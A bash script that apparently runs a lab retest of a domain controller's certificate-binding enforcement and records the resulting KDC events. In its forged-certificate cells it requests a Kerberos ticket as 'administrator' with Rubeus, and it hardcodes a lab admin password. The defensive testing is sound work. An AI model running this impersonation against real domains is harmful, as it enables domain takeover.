#!/usr/bin/env bash
# r1-item16.sh - item 16: KDC 39/40/41 matrix on the 707 DC.
#   ./w3b12/r1-item16.sh <cell>
# Cells: A-absent A-1 A-2 B-absent B-1 B-2 D-1 D-2
set -uo pipefail
cd "$(dirname "$0")/.."
EV=/opt/adcs-lab/evidence/05-retests/r1
mkdir -p "$EV"
CELL="${1:?cell}"

case "$CELL" in
  A-absent) CERT=c-nosid-bob; SCBE=absent; WHO=bob ;;
  A-1)      CERT=c-nosid-bob; SCBE=1; WHO=bob ;;
  A-2)      CERT=c-nosid-bob; SCBE=2; WHO=bob ;;
  B-absent) CERT=forged;      SCBE=absent; WHO=administrator ;;
  B-1)      CERT=forged;      SCBE=1; WHO=administrator ;;
  B-2)      CERT=forged;      SCBE=2; WHO=administrator ;;
  D-1)      CERT=c-predate;   SCBE=1; WHO=r1late ;;
  D-2)      CERT=c-predate;   SCBE=2; WHO=r1late ;;
  *) echo "unknown cell $CELL"; exit 2 ;;
esac

OUT="$EV/24-cell-$CELL.txt"
{
  echo "########## cell $CELL : cert=$CERT scbe=$SCBE at $(date -u +%d/%m/%Y\ %H:%M:%S) UTC ##########"
  ./w3b12/prun.sh ESC-DC01 w3b12/ps/w3b12-20-dc01-scbe.ps1 "r1-set-$CELL" -Scbe "$SCBE" -Tag "set-$CELL"
  echo "---------- authentication ----------"
  if [ "$CERT" = "forged" ]; then
    # certipy refuses a SID-mismatched cert client-side, so use Rubeus on SRV01
    ./w3b12/kali.sh 'cd /tmp/f46 && openssl pkcs12 -in c-forged -nodes -passin pass: -out c-forged.pem 2>/dev/null; openssl pkcs12 -export -in c-forged.pem -passout pass:lab -out /tmp/c-forged-lab.pfx 2>/dev/null; echo reexported' | tail -1
    ./w3b9/push.sh ESC-SRV01 /tmp/c-forged-lab.pfx forged.pfx >/dev/null 2>&1
    VBM="VBoxManage"
    "$VBM" guestcontrol ESC-SRV01 run --exe 'C:\Windows\System32\cmd.exe' --username Administrator --password 'P@ssw0rd' --wait-stdout --timeout 180000 \
      -- /c "C:\tools\Rubeus.exe asktgt /user:$WHO /domain:lab.local /certificate:C:\lab\forged.pfx /password:lab /dc:10.0.0.10 /nowrap > C:\lab\out\rubeus-$CELL.txt 2>&1" >/dev/null 2>&1
    "$VBM" guestcontrol ESC-SRV01 copyfrom --username Administrator --password 'P@ssw0rd' \
      "C:\\lab\\out\\rubeus-$CELL.txt" "C:\\labdata\\VirtualBox VMs\\adcs-lab\\staging\\rubeus-$CELL.txt" >/dev/null 2>&1
    tail -6 "/opt/virtualbox VMs/adcs-lab/staging/rubeus-$CELL.txt" | tr -d '\r'
  else
    ./w3b12/kali.sh "cd /tmp/r1c && rm -f $CELL.ccache && certipy auth -pfx $CERT.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 2>&1 | tail -10"
  fi
  echo "---------- events ----------"
  ./w3b12/prun.sh ESC-DC01 w3b12/ps/w3b12-24-dc01-kdc-events.ps1 "r1-ev-$CELL" -Tag "after-$CELL" -SinceMinutes 2
} 2>&1 | tr -d '\r' | tee "$OUT" | tail -40
